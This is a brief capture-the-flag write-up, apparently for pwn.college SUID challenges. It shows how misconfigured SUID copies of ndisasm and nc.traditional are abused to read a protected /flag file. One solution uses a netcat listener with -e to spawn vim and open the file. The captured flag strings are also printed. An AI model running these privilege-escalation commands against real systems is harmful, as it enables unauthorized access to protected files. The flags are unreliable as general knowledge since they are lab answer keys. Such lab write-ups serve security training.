<details>
  <summary><b>ndisasm</b></summary>

```bash
/babysuid_ndisasm /flag | cut -d ' ' -f 3 | tr -d '\n' | python2 -c 'print raw_input().decode("hex")'
# pwn_college{6e2b53bfbcdb7e523ba36f17696dbac117500835}
```
</details>

<details>
  <summary><b>nc.traditional</b></summary>

```bash
/babysuid_nc.traditional -nvlp 4444 -e '/usr/bin/vim' &
/babysuid_nc.traditional -nv 127.0.0.1 4444
# :e /flag
# pwn_college{1c1332f3ac1ba0214831e8862cb94156dea8773b}
```
</details>